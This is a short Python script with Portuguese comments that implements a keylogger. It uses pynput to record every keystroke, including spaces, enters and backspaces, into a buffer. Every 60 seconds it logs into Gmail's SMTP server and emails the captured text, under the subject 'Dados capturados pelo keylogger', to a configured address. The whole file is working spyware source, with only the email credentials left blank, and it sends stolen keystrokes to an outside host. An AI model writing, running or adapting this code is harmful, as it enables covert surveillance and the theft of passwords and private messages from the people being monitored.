from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#Config de email
EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = ""



ignorar = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar:", e)
            server.quit()
        log = ""
    Timer(60, enviar_email).start()
    

def on_press(key):
    global log
    try:
        log += key.char
    #caso tenha excessao
    except AttributeError:
        #  with open("log.txt", "a", encoding="utf-8") as log:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.tab:
                log += "\t"
            elif key == keyboard.Key.backspace:
                log += "[<]"
            elif key == keyboard.Key.esc:
                log += " [ESC]\n"
            elif key in ignorar:
                pass
            else:
                pass

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()  